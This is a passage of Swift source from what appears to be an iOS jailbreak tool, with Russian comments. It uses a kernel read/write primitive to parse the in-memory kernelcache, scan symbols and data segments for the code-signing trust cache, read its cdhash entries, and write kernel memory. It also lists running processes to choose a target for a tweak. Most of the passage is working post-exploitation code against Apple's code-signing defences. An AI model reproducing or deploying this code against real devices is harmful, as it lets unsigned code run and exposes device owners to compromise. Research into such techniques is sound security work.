            let entryAddr = canonical + UInt64(headerSize) + UInt64(index) * UInt64(entrySize)
            guard let entry = readBytes(entryAddr, entrySize) else { return nil }
            let cdhash = [UInt8](entry.prefix(cdhashLength))
            guard cdhash.contains(where: { $0 != 0 }), !cdhash.allSatisfy({ $0 == 0xFF }) else { return nil }
            guard let flags = le32(entry, 20), flags <= 0x00FFFFFF else { return nil }
        }
        return Header(address: canonical, version: version, numEntries: count, entrySize: entrySize)
    }

    private static func readExistingCdhashes(_ header: Header, details: inout [String]) -> Set<Data>? {
        guard let count = Int(exactly: header.numEntries), count > 0 else { return nil }
        let tableStart = header.address + UInt64(headerSize)
        var result = Set<Data>()
        let chunkEntries = 512
        var index = 0
        while index < count {
            let batch = min(chunkEntries, count - index)
            let address = tableStart + UInt64(index * header.entrySize)
            guard let chunk = readBytes(address, batch * header.entrySize) else { return nil }
            for entryIndex in 0..<batch {
                let start = entryIndex * header.entrySize
                result.insert(chunk.subdata(in: start..<(start + cdhashLength)))
            }
            index += batch
        }
        details.append("trust cache: прочитано записей \(count)")
        return result
    }

    // MARK: Kernel memory helpers

    private static func readBytes(_ address: UInt64, _ size: Int) -> Data? {
        guard address != 0, size > 0, size <= 4 * 1024 * 1024 else { return nil }
        var data = Data(count: size)
        let status: Int32 = data.withUnsafeMutableBytes { raw in
            guard let base = raw.bindMemory(to: UInt8.self).baseAddress else { return -1 }
            return RPJKrwKread(address, base, size)
        }
        return status == RPJKrwStatusOKValue() ? data : nil
    }

    private static func writeBytes(_ address: UInt64, _ data: Data) -> Bool {
        guard address != 0, !data.isEmpty else { return false }
        let status: Int32 = data.withUnsafeBytes { raw in
            guard let base = raw.bindMemory(to: UInt8.self).baseAddress else { return -1 }
            return RPJKrwKwrite(address, base, data.count)
        }
        return status == RPJKrwStatusOKValue()
    }

    private static func readU32(_ address: UInt64) -> UInt32? {
        guard let data = readBytes(address, 4) else { return nil }
        return le32(data, 0)
    }

    private static func readU64(_ address: UInt64) -> UInt64? {
        guard let data = readBytes(address, 8) else { return nil }
        return le64(data, 0)
    }

    private static func le32(_ data: Data, _ offset: Int) -> UInt32? {
        guard offset >= 0, offset + 4 <= data.count else { return nil }
        return data.withUnsafeBytes { raw -> UInt32 in
            raw.loadUnaligned(fromByteOffset: offset, as: UInt32.self).littleEndian
        }
    }

    private static func le64(_ data: Data, _ offset: Int) -> UInt64? {
        guard offset >= 0, offset + 8 <= data.count else { return nil }
        return data.withUnsafeBytes { raw -> UInt64 in
            raw.loadUnaligned(fromByteOffset: offset, as: UInt64.self).littleEndian
        }
    }

    private static func hexString(_ data: Data) -> String {
        return data.map { String(format: "%02x", $0) }.joined()
    }

    private static func pointerBits() -> UInt32? {
        let base = RPJKrwKernelBase()
        guard base != 0 else { return nil }
        return (base >> 40) == 0xffffff ? 39 : 42
    }

    private static func isKernelPointer(_ value: UInt64) -> Bool {
        guard let bits = pointerBits() else { return false }
        return isCopyWindowPointer(value, bits: bits)
    }

    /// Окно адресов, которые XNU принимает в copy_validate_kernel_addr
    /// (osfmk/mach/arm/vm_param.h): 39 бит — VM_MIN_KERNEL_ADDRESS
    /// 0xffffffdc00000000 .. VM_MAX_KERNEL_ADDRESS 0xfffffffbffffffff;
    /// 42 бита — 0xfffffe0000000000 .. 0xfffffecfffffffff.
    /// Значение 0xffffffcc080385b0 канонично выглядит указателем ядра, но лежит
    /// ниже VM_MIN_KERNEL_ADDRESS: copyout паникует «kaddr not in kernel»
    /// (@copyio.c:410) ещё до zone_element_bounds_check.
    private static func isCopyWindowPointer(_ value: UInt64, bits: UInt32) -> Bool {
        let canonical = canonicalPointer(value, bits: bits)
        guard canonical != 0 else { return false }
        if bits == 39 {
            return canonical >= 0xffffffdc00000000 && canonical <= 0xfffffffbffffffff
        }
        if bits == 42 {
            return canonical >= 0xfffffe0000000000 && canonical <= 0xfffffecfffffffff
        }
        return false
    }

    private static func canonicalPointer(_ value: UInt64, bits: UInt32) -> UInt64 {
        guard bits == 39 || bits == 42 else { return 0 }
        let mask = (UInt64(1) << bits) - 1
        var canonical = value & mask
        if canonical & (UInt64(1) << (bits - 1)) != 0 {
            canonical |= ~mask
        }
        return canonical
    }

    private static func isCanonicalKernelPointer(_ value: UInt64, bits: UInt32) -> Bool {
        let canonical = canonicalPointer(value, bits: bits)
        let top = canonical >> 32
        if bits == 39 {
            return top >= 0xffffffc0 && top <= 0xfffffff0
        }
        return top >= 0xfffffc00 && top <= 0xfffffeff
    }

    /// Собирает объединённые диапазоны сегментов, которые остаются смэппленными.
    /// Из них вычитаются дыры сегментов, PTEs которых XNU очищает после boot:
    /// сегмент-контейнер (например __DATA) может покрывать размэппленный
    /// __KLDDATA или __BOOTDATA, и чтение такого адреса паникует.
    private static func buildMappedRanges(from images: [KernelImage], bits: UInt32) -> [MappedRange] {
        func segmentRange(_ segment: Segment, _ image: KernelImage) -> MappedRange? {
            guard segment.vmsize > 0, segment.vmaddr >= image.textVMAddr else { return nil }
            let runtimeSegment = image.runtimeBase &+ (segment.vmaddr &- image.textVMAddr)
            let start = canonicalPointer(runtimeSegment, bits: bits)
            guard start != 0, isCopyWindowPointer(start, bits: bits),
                  segment.vmsize <= UInt64.max - start else { return nil }
            let end = start &+ segment.vmsize &- 1
            guard isCopyWindowPointer(end, bits: bits) else { return nil }
            return MappedRange(min: start, max: end)
        }
        func merge(_ list: [MappedRange]) -> [MappedRange] {
            let sorted = list.sorted { $0.min < $1.min }
            var merged: [MappedRange] = []
            for range in sorted {
                if let last = merged.last, range.min <= last.max + 1 {
                    if range.max > last.max {
                        merged[merged.count - 1] = MappedRange(min: last.min, max: range.max)
                    }
                } else {
                    merged.append(range)
                }
            }
            return merged
        }
        var ranges: [MappedRange] = []
        var holes: [MappedRange] = []
        for image in images {
            for segment in image.segments {
                guard let range = segmentRange(segment, image) else { continue }
                if residentSegmentNames.contains(segment.name) {
                    ranges.append(range)
                } else {
                    holes.append(range)
                }
            }
        }
        let mapped = merge(ranges)
        let mergedHoles = merge(holes)
        var result: [MappedRange] = []
        for range in mapped {
            var pieces = [range]
            for hole in mergedHoles where hole.max >= range.min && hole.min <= range.max {
                var remaining: [MappedRange] = []
                for piece in pieces {
                    if hole.max < piece.min || hole.min > piece.max {
                        remaining.append(piece)
                        continue
                    }
                    if hole.min > piece.min {
                        remaining.append(MappedRange(min: piece.min, max: hole.min - 1))
                    }
                    if hole.max < piece.max {
                        remaining.append(MappedRange(min: hole.max + 1, max: piece.max))
                    }
                }
                pieces = remaining
                if pieces.isEmpty { break }
            }
            result.append(contentsOf: pieces)
        }
        return result
    }

    /// Диапазон [address, address + length) целиком лежит в известном
    /// смэппленном сегменте ядра или кекста. Чтение адресов вне этих диапазонов
    /// (дыры KVA между zone map и образом ядра) через copyout даёт LLC bus error.
    private static func isMappedKernelAddress(_ address: UInt64, length: Int) -> Bool {
        guard length > 0, !mappedRanges.isEmpty, let bits = pointerBits() else { return false }
        let start = canonicalPointer(address, bits: bits)
        guard start != 0, isCopyWindowPointer(start, bits: bits) else { return false }
        let size = UInt64(length)
        guard size <= UInt64.max - start else { return false }
        let end = start &+ size &- 1
        guard isCopyWindowPointer(end, bits: bits) else { return false }
        var low = 0
        var high = mappedRanges.count - 1
        while low <= high {
            let mid = (low + high) / 2
            let range = mappedRanges[mid]
            if end < range.min {
                high = mid - 1
            } else if start > range.max {
                low = mid + 1
            } else {
                return start >= range.min && end <= range.max
            }
        }
        return false
    }

    // MARK: Безопасные чтения вне zone map

    /// Кандидаты уже отфильтрованы по mappedRanges (резидентные сегменты
    /// образа ядра), поэтому отдельный скан zone_info не нужен: он сам читал
    /// мегабайты через kernel R/W и мог паниковать на guard-страницах.
    private static func isZoneMapAddress(_ address: UInt64) -> Bool {
        return !isMappedKernelAddress(address, length: 1)
    }

    // MARK: Образ Mach-O в памяти ядра (ядро или кекст из fileset)

    private struct KernelImage {
        let identifier: String
        let runtimeBase: UInt64
        let slide: UInt64
        let textVMAddr: UInt64
        let segments: [Segment]
        let symtab: SymbolTable?
        let filesetEntries: [FilesetEntry]

        static func filesetImages(kernelBase: UInt64, slide: UInt64,
                                  details: inout [String]) -> [KernelImage]? {
            guard let main = KernelImage(identifier: "com.apple.kernel", runtimeBase: kernelBase,
                                         slide: slide) else {
                details.append("заголовок Mach-O ядра не прочитан")
                return nil
            }
            var images: [KernelImage] = [main]
            // base указывает на Mach-O самого ядра (com.apple.kernel) в
            // __PRELINK_TEXT; список LC_FILESET_ENTRY с кекстами лежит в
            // заголовке kernelcache за 0x8000 байт до него (__TEXT контейнера).
            var filesetSource = main
            if main.filesetEntries.isEmpty, kernelBase > 0x8000 {
                let containerBase = kernelBase &- 0x8000
                if let container = KernelImage(identifier: "kc.container",
                                               runtimeBase: containerBase, slide: slide),
                   !container.filesetEntries.isEmpty,
                   container.segments.contains(where: {
                       $0.name == "__PRELINK_TEXT" && $0.vmaddr == main.textVMAddr
                   }) {
                    images.append(container)
                    filesetSource = container
                }
            }
            let bits: UInt32 = (kernelBase >> 40) == 0xffffff ? 39 : 42
            KernelTrustCache.mappedRanges = KernelTrustCache.buildMappedRanges(from: images, bits: bits)
            for entry in filesetSource.filesetEntries {
                if entry.id == "com.apple.kernel" { continue }
                let id = entry.id.lowercased()
                guard id.contains("amfi") || id.contains("mobilefileintegrity") ||
                    id.contains("trust") || id.contains("kernel") else { continue }
                let runtime = entry.vmaddr &+ slide
                // Заголовок кекста читаем только внутри заведомо смэппленного
                // диапазона: иначе kernel R/W паникует на дыре KVA.
                guard runtime != 0, KernelTrustCache.isKernelPointer(runtime),
                      KernelTrustCache.isMappedKernelAddress(runtime, length: 32) else { continue }
                if let image = KernelImage(identifier: entry.id, runtimeBase: runtime, slide: slide) {
                    images.append(image)
                }
            }
            let interesting = images.filter { image in
                let id = image.identifier.lowercased()
                return id.contains("amfi") || id.contains("mobilefileintegrity") ||
                    id.contains("trust") || id.contains("kernel")
            }
            details.append("образы ядра: \(images.count), для поиска trust cache: \(interesting.map { $0.identifier }.joined(separator: ", "))")
            return images
        }

        init?(identifier: String, runtimeBase: UInt64, slide: UInt64) {
            guard KernelTrustCache.isKernelPointer(runtimeBase),
                  let header = KernelTrustCache.readBytes(runtimeBase, 32),
                  let magic = KernelTrustCache.le32(header, 0),
                  magic == 0xFEEDFACF,
                  let ncmds = KernelTrustCache.le32(header, 16),
                  let sizeofcmds = KernelTrustCache.le32(header, 20),
                  ncmds > 0, ncmds < 8192, sizeofcmds >= 8, sizeofcmds <= 0x80000 else {
                return nil
            }
            guard let commands = KernelTrustCache.readBytes(runtimeBase + 32, Int(sizeofcmds)) else {
                return nil
            }
            var segments: [Segment] = []
            var symtab: SymbolTable?
            var filesets: [FilesetEntry] = []
            var offset = 0
            for _ in 0..<ncmds {
                guard offset + 8 <= commands.count,
                      let cmd = KernelTrustCache.le32(commands, offset),
                      let cmdsize = KernelTrustCache.le32(commands, offset + 4),
                      cmdsize >= 8, offset + Int(cmdsize) <= commands.count else { break }
                let size = Int(cmdsize)
                if cmd == 0x19, size >= 72 { // LC_SEGMENT_64
                    let nameData = commands.subdata(in: offset + 8..<offset + 24)
                    var name = String(data: nameData, encoding: .ascii) ?? ""
                    name = name.trimmingCharacters(in: CharacterSet(charactersIn: "\0"))
                    let vmaddr = KernelTrustCache.le64(commands, offset + 24) ?? 0
                    let vmsize = KernelTrustCache.le64(commands, offset + 32) ?? 0
                    let fileoff = KernelTrustCache.le64(commands, offset + 40) ?? 0
                    let filesize = KernelTrustCache.le64(commands, offset + 48) ?? 0
                    segments.append(Segment(name: name, vmaddr: vmaddr, vmsize: vmsize,
                                            fileoff: fileoff, filesize: filesize))
                } else if cmd == 0x2, size >= 24 { // LC_SYMTAB
                    let symoff = KernelTrustCache.le32(commands, offset + 8) ?? 0
                    let nsyms = KernelTrustCache.le32(commands, offset + 12) ?? 0
                    let stroff = KernelTrustCache.le32(commands, offset + 16) ?? 0
                    let strsize = KernelTrustCache.le32(commands, offset + 20) ?? 0
                    symtab = SymbolTable(symoff: symoff, nsyms: nsyms, stroff: stroff, strsize: strsize)
                } else if cmd == 0x80000035, size >= 32 { // LC_FILESET_ENTRY
                    let vmaddr = KernelTrustCache.le64(commands, offset + 8) ?? 0
                    let entryId = KernelTrustCache.le32(commands, offset + 24) ?? 0
                    let stringStart = offset + Int(entryId)
                    if entryId < UInt32(size), stringStart < offset + size {
                        var bytes: [UInt8] = []
                        var cursor = stringStart
                        while cursor < offset + size, bytes.count < 128 {
                            let byte = commands[cursor]
                            if byte == 0 { break }
                            bytes.append(byte)
                            cursor += 1
                        }
                        let id = String(decoding: bytes, as: UTF8.self)
                        filesets.append(FilesetEntry(vmaddr: vmaddr, id: id))
                    }
                }
                offset += size
            }
            guard let text = segments.first(where: { $0.name == "__TEXT" }) ?? segments.first else {
                return nil
            }
            self.identifier = identifier
            self.runtimeBase = runtimeBase
            self.slide = slide
            self.textVMAddr = text.vmaddr
            self.segments = segments
            self.symtab = symtab
            self.filesetEntries = filesets
        }

        func runtimeAddress(forFileOffset fileOffset: UInt64) -> UInt64? {
            for segment in segments where segment.filesize > 0 {
                if fileOffset >= segment.fileoff, fileOffset < segment.fileoff + segment.filesize {
                    let runtimeSegment = runtimeBase &+ (segment.vmaddr &- textVMAddr)
                    return runtimeSegment &+ (fileOffset &- segment.fileoff)
                }
            }
            return nil
        }

        func trustCacheSymbolCandidates(details: inout [String]) -> [(name: String, address: UInt64)] {
            guard let symtab = symtab, symtab.nsyms > 0, symtab.nsyms <= 2_000_000,
                  symtab.strsize > 0, symtab.strsize <= 64 * 1024 * 1024 else {
                details.append("\(identifier): таблица символов недоступна")
                return []
            }
            // 1. Строковая таблица: собираем смещения имён с trust и cache.
            var nameOffsets: [UInt32: String] = [:]
            let chunkSize: UInt32 = 65_536
            var carry = Data()
            var carryStart: UInt32 = 0
            var consumed: UInt32 = 0
            let scanLimit = min(symtab.strsize, 256 * 1024)
            while consumed < scanLimit, nameOffsets.count <= 512,
                  !KernelTrustCache.discoveryExpired() {
                let size = min(chunkSize, scanLimit - consumed)
                guard let address = runtimeAddress(forFileOffset: UInt64(symtab.stroff + consumed)),
                      KernelTrustCache.isMappedKernelAddress(address, length: Int(size)),
                      let chunk = KernelTrustCache.readBytes(address, Int(size)) else { break }
                let combined = carry + chunk
                let bytes = [UInt8](combined)
                var nameStart = 0
                var cursor = 0
                while cursor < bytes.count {
                    if bytes[cursor] == 0 {
                        if cursor > nameStart, cursor - nameStart <= 128 {
                            let name = String(decoding: bytes[nameStart..<cursor], as: UTF8.self)
                            let lower = name.lowercased()
                            if lower.contains("trust"), lower.contains("cache"),
                               !name.isEmpty, nameOffsets.count <= 512 {
                                nameOffsets[carryStart + UInt32(nameStart)] = name
                            }
                        }
                        nameStart = cursor + 1
                    }
                    cursor += 1
                }
                if nameStart < bytes.count {
                    carry = Data(bytes[nameStart..<bytes.count])
                    carryStart = carryStart + UInt32(nameStart)
                } else {
                    carry = Data()
                    carryStart = carryStart + UInt32(bytes.count)
                }
                consumed += size
            }
            guard !nameOffsets.isEmpty else { return [] }
            // 2. Таблица nlist_64: сопоставляем strx и n_value.
            var result: [(name: String, address: UInt64)] = []
            let entriesPerChunk = 2048
            var symbolIndex: UInt32 = 0
            while symbolIndex < symtab.nsyms, result.count <= 64,
                  !KernelTrustCache.discoveryExpired() {
                let batch = min(UInt32(entriesPerChunk), symtab.nsyms - symbolIndex)
                let offset = UInt64(symtab.symoff) + UInt64(symbolIndex) * 16
                guard let address = runtimeAddress(forFileOffset: offset),
                      KernelTrustCache.isMappedKernelAddress(address, length: Int(batch) * 16),
                      let chunk = KernelTrustCache.readBytes(address, Int(batch) * 16) else { break }
                for index in 0..<Int(batch) {
                    let base = index * 16
                    guard let strx = KernelTrustCache.le32(chunk, base),
                          let name = nameOffsets[strx],
                          let value = KernelTrustCache.le64(chunk, base + 8), value != 0 else { continue }
                    result.append((name, value))
                }
                symbolIndex += batch
            }
            // Предпочитаем имена со словом list (указатель на список/таблицу).
            result.sort { lhs, rhs in
                let l = lhs.name.lowercased().contains("list")
                let r = rhs.name.lowercased().contains("list")
                if l != r { return l }
                return lhs.name < rhs.name
            }
            details.append("\(identifier): символов-кандидатов trust cache: \(result.count)")
            return result
        }

        func scanDataSegmentPointers(details: inout [String]) -> Header? {
            let wanted: Set<String> = ["__DATA_CONST", "__DATA", "__DATA_DIRTY"]
            for segment in segments where wanted.contains(segment.name) &&
                segment.vmaddr >= textVMAddr && !KernelTrustCache.discoveryExpired() {
                let scanBytes = min(segment.vmsize, 384 * 1024)
                guard scanBytes >= 8 else { continue }
                let runtimeSegment = runtimeBase &+ (segment.vmaddr &- textVMAddr)
                var candidatePointers = Set<UInt64>()
                let chunkSize = 64 * 1024
                var scanned: UInt64 = 0
                while scanned < scanBytes, candidatePointers.count <= 1024,
                      !KernelTrustCache.discoveryExpired() {
                    let size = Int(min(UInt64(chunkSize), scanBytes - scanned))
                    let address = runtimeSegment + scanned
                    guard KernelTrustCache.isMappedKernelAddress(address, length: size),
                          let chunk = KernelTrustCache.readBytes(address, size) else { break }
                    let words = size / 8
                    for word in 0..<words {
                        guard let raw = KernelTrustCache.le64(chunk, word * 8) else { continue }
                        if KernelTrustCache.isKernelPointer(raw),
                           KernelTrustCache.isMappedKernelAddress(raw, length: KernelTrustCache.headerSize) {
                            candidatePointers.insert(raw)
                            if candidatePointers.count > 1024 { break }
                        }
                    }
                    scanned += UInt64(size)
                }
                for pointer in candidatePointers.prefix(1024) {
                    if let header = KernelTrustCache.validateHeader(at: pointer) {
                        details.append("\(identifier): указатель на trust cache в сегменте \(segment.name)")
                        return header
                    }
                }
            }
            return nil
        }
    }
}

// MARK: - Process state

/// Наблюдение за процессами (состояние после запуска Sileo/целевого процесса твика).
enum ProcessInspector {
    private static func snapshot() -> [(pid: pid_t, comm: String)] {
        var mib: [Int32] = [CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0]
        var size = 0
        guard sysctl(&mib, 4, nil, &size, nil, 0) == 0, size > 0 else { return [] }
        var buffer = [UInt8](repeating: 0, count: size)
        guard sysctl(&mib, 4, &buffer, &size, nil, 0) == 0, size > 0 else { return [] }
        let stride = MemoryLayout<kinfo_proc>.stride
        guard stride > 0 else { return [] }
        let count = size / stride
        var result: [(pid: pid_t, comm: String)] = []
        for index in 0..<count {
            let pid = buffer.withUnsafeBytes { raw -> pid_t in
                let info = raw.loadUnaligned(fromByteOffset: index * stride, as: kinfo_proc.self)
                return info.kp_proc.p_pid
            }
            guard pid > 0 else { continue }
            let comm = buffer.withUnsafeBytes { raw -> String in
                let info = raw.loadUnaligned(fromByteOffset: index * stride, as: kinfo_proc.self)
                var tuple = info.kp_proc.p_comm
                let bytes = withUnsafeBytes(of: &tuple) { rawTuple -> [UInt8] in
                    return Array(rawTuple.prefix(while: { $0 != 0 }))
                }
                return String(decoding: bytes, as: UTF8.self)
            }
            result.append((pid, comm))
        }
        return result
    }

    /// Ищет запущенный процесс по имени p_comm через sysctl KERN_PROC_ALL.
    static func runningProcess(named name: String) -> pid_t? {
        return snapshot().first(where: { $0.comm == name })?.pid
    }

    /// Имена запущенных процессов (для выбора цели твика).
    static func runningProcessNames() -> [String] {
        return Array(Set(snapshot().map { $0.comm }.filter { !$0.isEmpty })).sorted()
    }
}
